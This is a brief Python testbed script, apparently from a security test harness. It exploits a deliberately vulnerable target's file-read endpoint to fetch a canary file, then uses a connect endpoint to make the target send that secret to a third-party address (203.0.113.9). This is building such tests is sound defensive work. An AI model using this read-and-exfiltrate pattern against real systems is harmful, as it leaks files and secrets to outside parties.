"""Testbed scenario canary-beacon: reads the target's canary and makes the target send it to a third party."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None

secret = (get("/vuln/read", path="/pyre-canary/canary.txt") or "").strip()
print(get("/vuln/connect", host="203.0.113.9", port="80", data=secret))
